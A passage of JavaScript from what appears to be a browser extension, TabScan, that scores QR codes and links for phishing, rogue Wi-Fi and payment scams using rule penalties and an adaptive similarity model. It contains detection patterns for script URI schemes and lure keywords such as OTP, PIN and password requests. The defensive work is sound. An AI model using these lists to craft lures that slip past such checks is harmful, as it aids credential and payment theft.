    allowlistDomains = [],
    threatFeedMatch,
  } = input;

  const payload = parsePayload(rawContent);
  const reasons = [];
  let payloadPenalty = 0;

  if (payload.type === "dangerous_scheme") {
    reasons.push({
      code: "DANGEROUS_SCHEME",
      severity: "critical",
      title: "Blocked executable/script URI scheme",
      detail: `Contains a "${payload.fields.Scheme}" payload that can execute scripts or inject malicious content.`,
      penalty: 92,
    });
    payloadPenalty += 92;
  } else if (payload.type === "app_deeplink") {
    reasons.push({
      code: "APP_DEEPLINK",
      severity: "high",
      title: "External app deep-link trigger",
      detail: `Attempts to launch a native app handler (${payload.fields.Scheme}). Verify before opening.`,
      penalty: 40,
    });
    payloadPenalty += 40;
  } else if (payload.type === "otpauth") {
    reasons.push({
      code: "OTPAUTH_PROVISION",
      severity: "medium",
      title: "2FA Authenticator token provisioning",
      detail: "Confirm this 2FA QR came directly from your own account settings.",
      penalty: 32,
    });
    payloadPenalty += 32;
  } else if (payload.type === "wifi") {
    const sec = (payload.fields.Security || "").toLowerCase();
    const ssid = (payload.fields.SSID || "").toLowerCase();
    const evilTwinName = /(free|public|guest|airport|hotel|starbucks|cafe|wifi)/i.test(ssid);
    if (sec.includes("open") || sec.includes("wep")) {
      const p = evilTwinName ? 58 : 44;
      reasons.push({
        code: "WIFI_INSECURE",
        severity: evilTwinName ? "critical" : "high",
        title: "Unencrypted or weak Wi-Fi network",
        detail: `Joining "${payload.fields.SSID}" (${payload.fields.Security}) exposes traffic to eavesdropping.`,
        penalty: p,
      });
      payloadPenalty += p;
    } else {
      reasons.push({
        code: "WIFI_VERIFY",
        severity: "medium",
        title: "Automatic Wi-Fi join request",
        detail: `Verify that "${payload.fields.SSID}" is a network you trust before joining.`,
        penalty: 26,
      });
      payloadPenalty += 26;
    }
  } else if (payload.type === "payment") {
    const note = (payload.fields.Note || "").toLowerCase();
    const lureNote = /(kyc|refund|prize|winner|verify|urgent|tax|customs|fee|claim|airdrop)/i.test(note);
    const p = lureNote ? 60 : 32;
    reasons.push({
      code: "PAYMENT_VERIFY",
      severity: lureNote ? "critical" : "medium",
      title: lureNote ? "Suspicious payment lure detected" : "Financial payment request",
      detail: `Double-check recipient (${payload.fields["Payee Name"] || payload.fields.Address || "payee"}) before authorizing payment.`,
      penalty: p,
    });
    payloadPenalty += p;
  } else if (payload.type === "sms" || payload.type === "phone") {
    const msg = (payload.fields.Message || "").toLowerCase();
    const hasLure = Boolean(payload.url) || /(otp|code|bank|pin|verify|confirm|password)/i.test(msg);
    const p = hasLure ? 58 : 32;
    reasons.push({
      code: "TELECOM_TRIGGER",
      severity: hasLure ? "critical" : "medium",
      title: hasLure ? "Suspicious SMS / call trigger with lure content" : "Automatic SMS / call trigger",
      detail: "Confirm the phone number and message before sending to avoid premium-rate or OTP scams.",
      penalty: p,
    });
    payloadPenalty += p;
  } else if (payload.type === "email") {
    reasons.push({
      code: "EMAIL_TRIGGER",
      severity: "info",
      title: "Pre-filled email action",
      detail: `Opens your email client addressed to ${payload.fields.To || "recipient"}.`,
      penalty: 10,
    });
    payloadPenalty += 10;
  }

  if (payload.defanged) {
    reasons.push({
      code: "DEFANGED_URL",
      severity: "high",
      title: "Obfuscated 'hxxp' scheme detected",
      detail: "URL uses 'hxxp' notation often seen in threat reports or obfuscated links.",
      penalty: 34,
    });
    payloadPenalty += 34;
  }

  const displayTarget = resolvedUrl || payload.url;
  let cleanTrusted = false;
  let mlAssessment;

  if (payload.url) {
    const lowerUrl = payload.url.trim().toLowerCase();
    if (/^(javascript|data|vbscript|file|blob):/.test(lowerUrl)) {
      reasons.push({
        code: "DANGEROUS_EMBEDDED_SCHEME",
        severity: "critical",
        title: "Dangerous script/executable URI embedded in payload",
        detail: `Embedded URL uses unsafe scheme "${lowerUrl.split(":")[0]}:".`,
        penalty: 90,
      });
      payloadPenalty += 90;
    } else {
      const res = evaluateUrl(
        payload.url,
        anchorText,
        sourcePageUrl,
        allowlistDomains,
        reasons,
        source,
        onlineModel
      );
      cleanTrusted = res.isTrusted;
      mlAssessment = res.mlAssessment;
    }
  }

  if (resolvedUrl && payload.url && resolvedUrl !== payload.url) {
    const destReasons = [];
    const destRes = evaluateUrl(
      resolvedUrl,
      anchorText,
      sourcePageUrl,
      allowlistDomains,
      destReasons,
      source,
      onlineModel
    );
    for (const dr of destReasons) {
      if (!reasons.some((r) => r.code === dr.code)) {
        reasons.push({ ...dr, title: `Final destination: ${dr.title}` });
      }
    }
    if (
      destRes.mlAssessment &&
      (!mlAssessment || destRes.mlAssessment.scamProbability > mlAssessment.scamProbability)
    ) {
      mlAssessment = destRes.mlAssessment;
    }
    if (destReasons.length === 0 && destRes.isTrusted) {
      const shortIdx = reasons.findIndex((r) => r.code === "URL_SHORTENER");
      if (shortIdx !== -1) {
        reasons[shortIdx] = {
          ...reasons[shortIdx],
          severity: "info",
          title: "Shortened link resolved to trusted domain",
          detail: `Expanded safely to ${destRes.hostname}.`,
          penalty: 6,
        };
      }
      if (destRes.mlAssessment) mlAssessment = destRes.mlAssessment;
      cleanTrusted = true;
    }
  }

  if (threatFeedMatch) {
    reasons.unshift({
      code: "THREAT_FEED_HIT",
      severity: "critical",
      title: `Flagged by ${threatFeedMatch.provider}`,
      detail: `Confirmed ${threatFeedMatch.threatType} threat in live security intelligence feed.`,
      penalty: 95,
    });
    if (mlAssessment) {
      mlAssessment = {
        ...mlAssessment,
        scamProbability: 99,
        confidence: 99,
        featureSummary: `Confirmed malware/phishing threat via ${threatFeedMatch.provider}`,
      };
    }
  }

  // Combine rule penalties and ML probability smoothly so strong rule hits cannot be masked
  const maxRulePenalty = reasons.reduce((acc, r) => Math.max(acc, r.penalty || 0), 0);
  const sumRulePenalties = reasons.reduce((acc, r) => acc + (r.penalty || 0), 0);
  let score;
  if (mlAssessment) {
    const mlScore = 100 - mlAssessment.scamProbability;
    const ruleScore = Math.max(0, 100 - Math.round(maxRulePenalty * 0.85 + Math.max(0, sumRulePenalties - maxRulePenalty) * 0.45));
    score = Math.max(0, Math.min(100, Math.min(mlScore, ruleScore) - payloadPenalty - (threatFeedMatch ? 95 : 0)));
  } else {
    score = Math.max(0, Math.min(100, 100 - sumRulePenalties));
  }

  const hasCritical = reasons.some((r) => r.severity === "critical");
  const verdict = hasCritical || score < 45 ? "dangerous" : score < 76 ? "caution" : "safe";

  if (reasons.length === 0) {
    reasons.push({
      code: "CLEAN_VERIFIED",
      severity: "info",
      title: cleanTrusted
        ? "Verified HTTPS domain & clean ML profile"
        : payload.type === "url"
        ? "HTTPS link passed ML & structure checks"
        : "Benign payload with no executable threats",
      detail: mlAssessment
        ? `${mlAssessment.modelVersion}: ${mlAssessment.featureSummary}.`
        : payload.type === "url"
        ? "Passed scheme, homograph, impersonation, and download safety checks."
        : "Decoded content is informational and does not trigger unsafe actions.",
      penalty: 0,
    });
  }

  const headline =
    verdict === "dangerous"
      ? source === "qr"
        ? "Dangerous QR Code Detected"
        : "Dangerous Link Detected"
      : verdict === "caution"
      ? source === "qr"
        ? "Proceed with Caution — Review QR Payload"
        : "Suspicious or Masked Link"
      : source === "qr"
      ? "Safe QR Code"
      : "Safe to Click";

  const recommendation =
    verdict === "dangerous"
      ? "Do not trust or authorize this destination. High-risk phishing, spoofing, or malware indicators were found."
      : verdict === "caution"
      ? "Verify the decoded destination and details above before opening."
      : `No malicious indicators found. Passed ${MODEL_VERSION} and transport checks.`;

  return {
    id: hashId(source, rawContent),
    source,
    rawContent,
    displayTarget: displayTarget || payload.summary,
    resolvedUrl,
    redirectChain,
    payload,
    verdict,
    score,
    headline,
    recommendation,
    reasons,
    sourcePageUrl,
    sourcePageTitle,
    anchorText,
    timestamp: Date.now(),
    threatFeedMatch,
    mlAssessment,
  };
}

function applyThreatHit(analysis, threatFeedMatch) {
  return analyzeScan({
    source: analysis.source,
    rawContent: analysis.rawContent,
    anchorText: analysis.anchorText,
    resolvedUrl: analysis.resolvedUrl,
    redirectChain: analysis.redirectChain,
    sourcePageUrl: analysis.sourcePageUrl,
    sourcePageTitle: analysis.sourcePageTitle,
    threatFeedMatch,
  });
}

function isKnownShortener(urlStr) {
  try {
    const h = new URL(urlStr).hostname.toLowerCase();
    return URL_SHORTENERS.has(h) || URL_SHORTENERS.has(getRegistrableDomain(h));
  } catch {
    return false;
  }
}

// =========================================================================
// Continuous Looping Feedback + Online Adaptive ML Model
// =========================================================================

const BRAND_MATCH_LIST = [
  "paypal", "google", "apple", "icloud", "microsoft", "office365", "amazon",
  "netflix", "chase", "wellsfargo", "bankofamerica", "citibank", "hdfc",
  "icici", "sbi", "paytm", "phonepe", "gpay", "upi", "coinbase", "binance",
  "metamask", "phantom", "ledger", "instagram", "whatsapp", "telegram",
  "facebook", "linkedin", "discord", "dhl", "fedex", "usps", "irs", "github",
  "openai", "chatgpt", "adobe", "docusign", "stripe", "steam", "roblox",
];

function templatize(str) {
  return str.toLowerCase().replace(/[0-9a-f]{16,}/g, "{hex}").replace(/\d+/g, "#");
}

function toTrigrams(str) {
  const clean = str
    .toLowerCase()
    .replace(/https?:\/\//g, "")
    .replace(/[^a-z0-9./?=&_-]+/g, " ")
    .replace(/\s+/g, " ")
    .trim();
  if (clean.length < 3) return clean ? [clean] : [];
  const set = new Set();
  for (let i = 0; i <= clean.length - 3 && set.size < 80; i++) {
    set.add(clean.slice(i, i + 3));
  }
  return Array.from(set);
}

function jaccard(a, b) {
  if (a.length === 0 && b.length === 0) return 0;
  const setA = new Set(a);
  const setB = new Set(b);
  let inter = 0;
  for (const x of setA) if (setB.has(x)) inter++;
  const union = setA.size + setB.size - inter;
  return union === 0 ? 0 : inter / union;
}

function extractBrandTarget(text) {
  const tokens = normalizeHomoglyphs(text.replace(/@/g, "a"))
    .split(/[^a-z]+/)
    .filter(Boolean);
  for (const b of BRAND_MATCH_LIST) {
    if (tokens.includes(b)) return b;
  }
  return undefined;
}

function classifyArchetype(analysis) {
  const codes = new Set(analysis.reasons.map((r) => r.code));
  if (codes.has("DANGEROUS_SCHEME") || codes.has("DANGEROUS_EMBEDDED_SCHEME")) return "Script / Scheme Injection";
  if (codes.has("THREAT_FEED_HIT") || codes.has("DANGEROUS_DOWNLOAD")) return "Malware Delivery QR/Link";
  if (analysis.payload.type === "payment") return "Payment / UPI Fraud Pattern";
  if (analysis.payload.type === "wifi") return "Rogue Wi-Fi Evil Twin";
  if (codes.has("BRAND_IMPERSONATION") || codes.has("HOMOGRAPH_IDN")) return "Brand Lookalike Phishing";
  if (codes.has("ANCHOR_MISMATCH") || codes.has("CREDENTIAL_MASKING")) return "Deceptive Link Masking";
  if (codes.has("URL_SHORTENER")) return "Shortener Redirect Trap";
  if (codes.has("PHISHING_TERM_DETECTED") || codes.has("PHISHING_KEYWORDS") || codes.has("HIGH_ABUSE_TLD")) {
    return "Credential Harvesting Lure";
  }
  return `${analysis.payload.label} Scam Pattern`;
}

function extractPattern(analysis, feedbackState = "auto_observed") {
  const target = analysis.resolvedUrl || analysis.payload.url || analysis.rawContent;
  let hostTemplate = "";
  let pathTemplate = "";
  let queryKeys = [];
  let tld;
  try {
    const u = new URL(target);
    hostTemplate = templatize(u.hostname);
    pathTemplate =
      "/" +
      u.pathname
        .split("/")
        .filter(Boolean)
        .map((seg) =>
          /^\d+$/.test(seg) || /^[0-9a-f-]{8,}$/i.test(seg) || seg.length > 24
            ? "{id}"
            : templatize(seg)
        )
        .join("/");
    queryKeys = Array.from(new Set(Array.from(u.searchParams.keys()).map((k) => k.toLowerCase()))).sort();
    const parts = u.hostname.toLowerCase().split(".");
    if (parts.length >= 2) tld = `.${parts[parts.length - 1]}`;
  } catch {
    hostTemplate = templatize(analysis.payload.type);
    pathTemplate = templatize(target.slice(0, 80));
    queryKeys = Object.keys(analysis.payload.fields).map((k) => k.toLowerCase()).sort();
  }

  const brandText = `${target} ${analysis.anchorText || ""} ${analysis.payload.summary}`;
  const brandTarget = extractBrandTarget(brandText);
  const ruleCodes = Array.from(
    new Set(
      analysis.reasons
        .filter((r) => r.code !== "REPEAT_SCAM_PATTERN" && r.penalty > 0)
        .map((r) => r.code)
    )
  ).sort();

  const fingerprintStr = `${hostTemplate}${pathTemplate}?${queryKeys.join("&")} ${brandTarget || ""} ${analysis.payload.type}`;
  const trigrams = toTrigrams(fingerprintStr);
  const now = analysis.timestamp || Date.now();
  const weight =
    feedbackState === "confirmed_scam"
      ? 1.5
      : feedbackState === "false_positive"
      ? 0
      : analysis.verdict === "dangerous"
      ? 1.05
      : 0.75;

  return {
    id: analysis.id,
    source: analysis.source,
    payloadType: analysis.payload.type,
    lureArchetype: classifyArchetype(analysis),
    hostTemplate,
    pathTemplate,
    queryKeys,
    brandTarget,
    tld,
    ruleCodes,
    trigrams,
    verdict: analysis.verdict === "dangerous" ? "dangerous" : "caution",
    feedbackState,
    weight,
    encounters: 1,
    firstSeenAt: now,
    lastSeenAt: now,
    sampleTarget: analysis.displayTarget || target.slice(0, 96),
  };
}

function computeSimilarity(a, b) {
  if (a.payloadType !== b.payloadType && (!a.brandTarget || a.brandTarget !== b.brandTarget)) {
    return 0;
  }
  // Prevent generic shortener domain alone from false-matching unrelated short links
  const aIsGenericShortener = URL_SHORTENERS.has(a.hostTemplate);
  const bIsGenericShortener = URL_SHORTENERS.has(b.hostTemplate);
  if (aIsGenericShortener && bIsGenericShortener && b.feedbackState !== "confirmed_scam") {
    return 0;
  }

  let score = 0;
  let weightSum = 0;

  const triSim = jaccard(a.trigrams, b.trigrams);
  score += triSim * 35;
  weightSum += 35;

  weightSum += 22;
  if (a.hostTemplate && b.hostTemplate && !(aIsGenericShortener && bIsGenericShortener)) {
    if (a.hostTemplate === b.hostTemplate) {
      score += 22;
    } else {
      score += jaccard(toTrigrams(a.hostTemplate), toTrigrams(b.hostTemplate)) * 22;
    }
  }

  weightSum += 15;
  if (a.pathTemplate && b.pathTemplate) {
    if (a.pathTemplate === b.pathTemplate && a.pathTemplate !== "/") {
      score += 15;
    } else {
      score += jaccard(toTrigrams(a.pathTemplate), toTrigrams(b.pathTemplate)) * 15;
    }
  }

  weightSum += 12;
  if (a.queryKeys.length > 0 && b.queryKeys.length > 0) {
    score += jaccard(a.queryKeys, b.queryKeys) * 12;
  } else if (a.payloadType === b.payloadType && a.payloadType !== "url") {
    score += 6;
  }

  weightSum += 16;
  if (a.ruleCodes.length > 0 && b.ruleCodes.length > 0) {
    score += jaccard(a.ruleCodes, b.ruleCodes) * 16;
  }

  let pct = weightSum > 0 ? (score / weightSum) * 100 : 0;
  if (a.brandTarget && b.brandTarget && a.brandTarget === b.brandTarget && (a.ruleCodes.length > 0 || b.feedbackState === "confirmed_scam")) {
    pct += 16;
  }
  if (a.lureArchetype === b.lureArchetype && a.payloadType === b.payloadType && (a.ruleCodes.length > 0 || b.feedbackState === "confirmed_scam")) {
    pct += 8;
  }
  if (b.feedbackState === "confirmed_scam") {
    pct *= 1.08;
  }
  return Math.min(99, Math.round(pct));
}

const SIM_THRESHOLD_RISKY = 62;
const SIM_THRESHOLD_SAFE = 72;
const MAX_PATTERNS = 600;

function sanitizePatterns(patterns, allowlistDomains = []) {
  return patterns.filter((p) => {
    if (p.feedbackState !== "auto_observed" || p.payloadType !== "url") return true;
    return !(p.hostTemplate && !p.hostTemplate.includes("#") && isTrustedHost(p.hostTemplate, allowlistDomains));
  });
}

function createEmptyOnlineModel() {
  return {
    version: MODEL_VERSION,
    totalObserved: 0,
    safeObserved: 0,
    riskyObserved: 0,
    feedbackUpdates: 0,
    lastLearnedAt: 0,
    domainPriors: {},
    featureDeltas: {},
  };
}

function updateOnlineModel(model, analysis, explicitLabel = null) {
  const next = {
    ...createEmptyOnlineModel(),
    ...(model || {}),
    domainPriors: { ...(model?.domainPriors || {}) },
    featureDeltas: { ...(model?.featureDeltas || {}) },
  };

  const now = Date.now();
  next.totalObserved += 1;
  next.lastLearnedAt = now;

  let targetY = null;
  let lr = 0.04;
  if (explicitLabel === "confirmed_scam") {
    targetY = 1;
    lr = 0.28;
    next.feedbackUpdates += 1;
    next.riskyObserved += 1;
  } else if (explicitLabel === "false_positive") {
    targetY = 0;
    lr = 0.28;
    next.feedbackUpdates += 1;
    next.safeObserved += 1;
  } else if (analysis.verdict === "dangerous") {
    targetY = 1;
    lr = 0.06;
    next.riskyObserved += 1;
  } else if (analysis.verdict === "caution") {
    targetY = 0.72;
    lr = 0.03;
    next.riskyObserved += 1;
  } else {
    targetY = 0;
    lr = 0.03;
    next.safeObserved += 1;
  }

  const targetUrl = analysis.resolvedUrl || analysis.payload?.url;
  if (targetUrl && /^https?:\/\//i.test(targetUrl)) {
    try {
      const host = new URL(targetUrl).hostname.toLowerCase();
      const reg = getRegistrableDomain(host);
      const key = isMultiTenantHost(host) ? host : reg;
      if (!isTrustedHost(host)) {
        const cur = next.domainPriors[key] || 0;
        const delta = targetY >= 0.7 ? lr * 1.4 : -lr * 0.45;
        const updated = Math.max(-0.85, Math.min(2.8, Number((cur * 0.98 + delta).toFixed(4))));
        if (Math.abs(updated) >= 0.01) {
          next.domainPriors[key] = updated;
        }
        // Keep domainPriors bounded to 1500 entries
        const keys = Object.keys(next.domainPriors);
        if (keys.length > 1500) {
          delete next.domainPriors[keys[0]];
        }
      }
    } catch {
      // ignore invalid URL
    }
  }

  if (analysis.mlAssessment && targetY !== null) {
    const pred = (analysis.mlAssessment.scamProbability || 50) / 100;
    const err = targetY - pred;
    const tunable = new Set([
      "high_abuse_tld",
      "elevated_tld",
      "phishing_keywords",
      "url_shortener",
      "insecure_http",
      "high_entropy_dga",
      "deep_subdomains",
      "non_standard_port",
      "open_redirect_param",
      "multi_tenant_host",
      "qr_hidden_target",
    ]);
    for (const feat of analysis.mlAssessment.activeFeatures || []) {
      if (!tunable.has(feat)) continue;
      const cur = next.featureDeltas[feat] || 0;
      const updated = Math.max(-1.2, Math.min(1.8, Number((cur * 0.995 + lr * err).toFixed(4))));
      next.featureDeltas[feat] = updated;
    }
  }

  return next;
}

function applyLoopingFeedback(analysis, patterns, allowlistDomains = [], onlineModel = null) {
  const cleanPatterns = sanitizePatterns(patterns, allowlistDomains);
  const pat = extractPattern(analysis);

  let trusted = !!analysis.mlAssessment?.trustedDomainMatch;
  if (!trusted && analysis.payload.url) {
    try {
      const h = new URL(analysis.resolvedUrl || analysis.payload.url).hostname;
      trusted = isTrustedHost(h, allowlistDomains);
    } catch {
      trusted = false;
    }
  }

  if (
    !analysis.threatFeedMatch &&
    cleanPatterns.find(
      (p) =>
        p.feedbackState === "false_positive" &&
        (p.id === pat.id ||
          (p.payloadType === pat.payloadType &&
            p.hostTemplate === pat.hostTemplate &&
            (p.payloadType === "url" || p.pathTemplate === pat.pathTemplate)))
    )
  ) {
    const safeAnalysis = {
      ...analysis,
      verdict: "safe",
      score: Math.max(analysis.score, 92),
      headline: "Trusted by your TabScan feedback",
      recommendation:
        "You previously marked this destination as safe. Logged silently in your local history.",
      userFeedback: "false_positive",
    };
    const nextModel = updateOnlineModel(onlineModel, safeAnalysis);
    return { analysis: safeAnalysis, updatedPatterns: cleanPatterns, updatedModel: nextModel };
  }

  if (
    trusted &&
    analysis.verdict === "safe" &&
    !analysis.threatFeedMatch &&
    !cleanPatterns.find((p) => p.feedbackState === "confirmed_scam" && p.id === pat.id)
  ) {
    const nextModel = updateOnlineModel(onlineModel, analysis);
    return { analysis, updatedPatterns: cleanPatterns, updatedModel: nextModel };
  }

  const candidates = cleanPatterns.filter(
    (p) => p.feedbackState !== "false_positive" && p.weight > 0
  );
  let best = null;
  for (const cand of candidates) {
    if (cand.id === pat.id || (analysis.verdict === "safe" && cand.feedbackState !== "confirmed_scam")) {
      continue;
    }
    const sim = computeSimilarity(pat, cand);
    const threshold = analysis.verdict === "safe" ? SIM_THRESHOLD_SAFE : SIM_THRESHOLD_RISKY;
    if (sim >= threshold && (!best || sim > best.similarity)) {
      best = { pattern: cand, similarity: sim };
    }
  }

  let updatedAnalysis = analysis;
  const updatedPatterns = [...cleanPatterns];

  if (best) {
    const { pattern: matchedPat, similarity } = best;
    const penalty = Math.min(
      42,
      Math.round((similarity / 100) * 32 * Math.min(1.35, matchedPat.weight))
    );
    const repeatMatch = {
      matched: true,
      similarity,
      matchedPatternId: matchedPat.id,
      matchedArchetype: matchedPat.lureArchetype,
      previousEncounters: matchedPat.encounters,
      lastSeenAt: matchedPat.lastSeenAt,
      sampleTarget: matchedPat.sampleTarget,
      userConfirmed: matchedPat.feedbackState === "confirmed_scam",
      riskPenalty: penalty,
      explanation: `${similarity}% similar to a ${matchedPat.lureArchetype} you encountered before (${matchedPat.sampleTarget} · seen ${matchedPat.encounters}×).`,
    };
    const newScore = Math.max(4, analysis.score - penalty);
    const newVerdict =
      newScore < 50 || matchedPat.feedbackState === "confirmed_scam"
        ? "dangerous"
        : newScore < 76
        ? "caution"
        : analysis.verdict;
    const alreadyHasRepeat = analysis.reasons.some((r) => r.code === "REPEAT_SCAM_PATTERN");

    updatedAnalysis = {
      ...analysis,
      score: newScore,
      verdict: newVerdict,
      headline:
        newVerdict === "dangerous"
          ? `Recurring scam pattern detected (${similarity}% match)`
          : `Similar to past suspicious QR/link (${similarity}% match)`,
      recommendation:
        "TabScan's looping feedback model recognized this structure from a scam you saw earlier. Do not enter credentials or authorize payments.",
      repeatScamMatch: repeatMatch,
      reasons: alreadyHasRepeat
        ? analysis.reasons
        : [
            {
              code: "REPEAT_SCAM_PATTERN",
              severity: newVerdict === "dangerous" ? "critical" : "high",
              title: `Similar Scam Seen Before (${similarity}% Match)`,
              detail: repeatMatch.explanation,
              penalty,
            },
            ...analysis.reasons,
          ],
    };

    const idx = updatedPatterns.findIndex((p) => p.id === matchedPat.id);
    if (idx !== -1) {
      updatedPatterns[idx] = {
        ...updatedPatterns[idx],
        encounters: updatedPatterns[idx].encounters + 1,
        weight: Math.min(2, Number((updatedPatterns[idx].weight + 0.15).toFixed(2))),
        lastSeenAt: Date.now(),
      };
    }
  }

  if (updatedAnalysis.verdict !== "safe" && !trusted) {
    const existingIdx = updatedPatterns.findIndex((p) => p.id === pat.id);
    const nextPat = extractPattern(updatedAnalysis, "auto_observed");
    if (existingIdx !== -1) {
      const prev = updatedPatterns[existingIdx];
      updatedPatterns[existingIdx] = {
        ...nextPat,
        feedbackState: prev.feedbackState,
        weight: Math.max(prev.weight, nextPat.weight),
        encounters: prev.encounters + 1,
        firstSeenAt: prev.firstSeenAt,
        lastSeenAt: Date.now(),
      };
    } else {
      updatedPatterns.unshift(nextPat);
    }
  }

  const updatedModel = updateOnlineModel(onlineModel, updatedAnalysis);
  return {
    analysis: updatedAnalysis,
    updatedPatterns: updatedPatterns.slice(0, MAX_PATTERNS),
    updatedModel,
  };
}

function applyUserFeedback(analysis, label, patterns, onlineModel = null) {
  const pat = extractPattern(analysis, label);
  let nextPatterns = [...patterns];
  if (label === "false_positive") {
    nextPatterns = nextPatterns.filter(
      (p) =>
        !(
          p.feedbackState === "auto_observed" &&
          p.payloadType === pat.payloadType &&
          p.hostTemplate === pat.hostTemplate
        )
    );
  }
  const idx = nextPatterns.findIndex((p) => p.id === pat.id);
  if (idx !== -1) {
    nextPatterns[idx] = {
      ...nextPatterns[idx],
      ...pat,
      feedbackState: label,
      weight: label === "confirmed_scam" ? 1.65 : 0,
      encounters: nextPatterns[idx].encounters + 1,
      firstSeenAt: nextPatterns[idx].firstSeenAt,
      lastSeenAt: Date.now(),
    };
  } else {
    nextPatterns.unshift({
      ...pat,
      feedbackState: label,
      weight: label === "confirmed_scam" ? 1.65 : 0,
    });
  }

  const updatedAnalysis =
    label === "confirmed_scam"
      ? {
          ...analysis,
          verdict: "dangerous",
          score: Math.min(analysis.score, 15),
          headline: "Confirmed scam — saved to feedback loop",
          recommendation:
            "TabScan will immediately flag future QR codes or links with a similar structure.",
          userFeedback: "confirmed_scam",
        }
      : {
          ...analysis,
          verdict: "safe",
          score: Math.max(analysis.score, 94),
          headline: "Marked safe & trusted by you",
          recommendation:
            "Saved as trusted in TabScan. Future visits to this site stay silent.",
          userFeedback: "false_positive",
          repeatScamMatch: undefined,
        };

  const updatedModel = updateOnlineModel(onlineModel, updatedAnalysis, label);
  return {
    updatedAnalysis,
    updatedPatterns: nextPatterns.slice(0, MAX_PATTERNS),
    updatedModel,
  };
}



function localSimpleSummary(analysis) {
  const kind = analysis.source === "qr" ? "QR code" : "link";
  const label = analysis.verdict === "dangerous" ? "UNSAFE" : analysis.verdict === "caution" ? "SUSPICIOUS" : "SAFE";
  if (analysis.payload.type === "wifi") {
    const ssid = analysis.payload.fields.SSID || "a Wi-Fi network";
    const sec = analysis.payload.fields.Security || "unknown security";
    return analysis.verdict === "safe"
      ? `This QR code connects your device to Wi-Fi "${ssid}" (${sec}). It looks ${label}.`
      : `This QR code asks your device to join Wi-Fi "${ssid}" (${sec}). It is ${label} because untrusted or open Wi-Fi networks can expose your browsing data.`;
  }
  if (analysis.payload.type === "payment") {
    const payee = analysis.payload.fields["Payee Name"] || analysis.payload.fields["Payee ID"] || analysis.payload.fields.Address || "an external recipient";
    const amt = analysis.payload.fields.Amount ? ` for ${analysis.payload.fields.Amount}` : "";
    return `This ${kind} opens a payment request to "${payee}"${amt}. Marked ${label} — double-check the person and amount before paying.`;
  }
  if (analysis.payload.type === "dangerous_scheme") {
    return `This ${kind} tries to run hidden browser code (${analysis.payload.fields.Scheme || "script"}) instead of opening a normal website. It is UNSAFE — do not open it.`;
  }
  if (analysis.payload.type === "sms" || analysis.payload.type === "phone") {
    return `This ${kind} tries to send a text or start a phone call (${analysis.payload.summary}). Marked ${label} — confirm the number before proceeding.`;
  }
  if (analysis.payload.type === "contact") {
    return `This QR code shares a contact card (${analysis.payload.summary}). Verdict: ${label}.`;
  }
  if (analysis.payload.type === "calendar") {
    return `This QR code adds a calendar event (${analysis.payload.summary}). Verdict: ${label}.`;
  }
  let host = analysis.displayTarget;
  try { host = new URL(analysis.resolvedUrl || analysis.payload.url || "").hostname; } catch {}
  if (analysis.repeatScamMatch?.matched) {
    return `This ${kind} leads to "${host}" and looks ${analysis.repeatScamMatch.similarity}% like a scam you saw before. It is ${label} — do not enter passwords or pay.`;
  }
  if (analysis.verdict === "dangerous") {
    const reason = analysis.reasons[0]?.title || "phishing or spoofing signs";
    return `This ${kind} tries to send you to "${host}", which is UNSAFE (${reason.toLowerCase()}). Do not click or enter any personal details.`;
  }
  if (analysis.verdict === "caution") {
    const reason = analysis.reasons[0]?.title || "unverified destination";
    return `This ${kind} opens "${host}", which is SUSPICIOUS (${reason.toLowerCase()}). Check who sent it before trusting it.`;
  }
  return `This ${kind} opens "${host}". It looks SAFE with no signs of phishing, fake branding, or harmful downloads.`;
}

const jsx = Px(La(), 1);

function sendMsg(msg) {
  return new Promise((resolve) => {
    if (!chrome?.runtime?.sendMessage) {
      resolve({ ok: false, error: "Extension runtime unavailable" });
      return;
    }
    chrome.runtime.sendMessage(msg, (res) => {
      if (chrome.runtime.lastError || !res) {
        resolve({ ok: false, error: chrome.runtime.lastError?.message || "Unavailable" });
        return;
      }
      resolve(res);
    });
  });
}

function getOpenableUrl(item) {
  if (!item) return null;
  const raw = (item.resolvedUrl || item.payload?.url || "").trim();
  return /^https?:\/\//i.test(raw) ? raw : null;
}

function openScanInTab(item) {
  const target = getOpenableUrl(item);
  if (!target) return;
  if (
    item.verdict === "dangerous" &&
    !window.confirm(`TabScan marked this QR code UNSAFE (${item.score}/100):\n\n${target}\n\nOpen in a new browser tab anyway?`)
  ) {
    return;
  }
  if (chrome?.tabs?.create) {
    chrome.tabs.create({ url: target, active: true }).catch(() => {
      window.open(target, "_blank", "noopener,noreferrer");
    });
  } else {
    window.open(target, "_blank", "noopener,noreferrer");
  }
}

function TabScanCameraScanner() {
  const videoRef = (0, u0.useRef)(null);
  const canvasRef = (0, u0.useRef)(null);
  const streamRef = (0, u0.useRef)(null);
  const intervalRef = (0, u0.useRef)(null);
  const lastScanRef = (0, u0.useRef)(null);
  const detectorRef = (0, u0.useRef)(null);
  const inFlightRef = (0, u0.useRef)(false);

  const [camLive, setCamLive] = (0, u0.useState)(false);
  const [facing, setFacing] = (0, u0.useState)("environment");
  const [status, setStatus] = (0, u0.useState)("Click Start Camera and hold any QR code inside the frame.");
  const [errMsg, setErrMsg] = (0, u0.useState)(null);
  const [busy, setBusy] = (0, u0.useState)(false);
  const [current, setCurrent] = (0, u0.useState)(null);
  const [recent, setRecent] = (0, u0.useState)([]);
  const [fbToast, setFbToast] = (0, u0.useState)(null);

  const stopCamera = (0, u0.useCallback)(() => {
    if (intervalRef.current) {
      window.clearInterval(intervalRef.current);
      intervalRef.current = null;
    }
    if (streamRef.current) {
      for (const tr of streamRef.current.getTracks()) tr.stop();
      streamRef.current = null;
    }
    if (videoRef.current) videoRef.current.srcObject = null;
    setCamLive(false);
  }, []);

  const handleDecoded = (0, u0.useCallback)(async (raw) => {
    const clean = raw.trim();
    if (!clean) return;
    const now = Date.now();
    if (lastScanRef.current && lastScanRef.current.value === clean && now - lastScanRef.current.at < 1800) return;
    lastScanRef.current = { value: clean, at: now };
    setBusy(true);
    setStatus("QR detected! Running TabScan ML v3.0...");
    const localPreview = analyzeScan({
      source: "qr",
      rawContent: clean,
      sourcePageUrl: "tabscan://camera-scanner",
      sourcePageTitle: "TabScan Live Camera Scanner",
    });
    const immediate = { ...localPreview, simpleSummary: localSimpleSummary(localPreview), summaryProvider: "local_simple" };
    setCurrent(immediate);
    setRecent((prev) => [immediate, ...prev.filter((x) => x.id !== immediate.id)].slice(0, 6));
    try {
      const bgPromise = sendMsg({
        type: "ANALYZE_AND_RECORD",
        payload: {
          source: "qr",
          rawContent: clean,
          sourcePageUrl: "tabscan://camera-scanner",
          sourcePageTitle: "TabScan Live Camera Scanner",
        },
      });
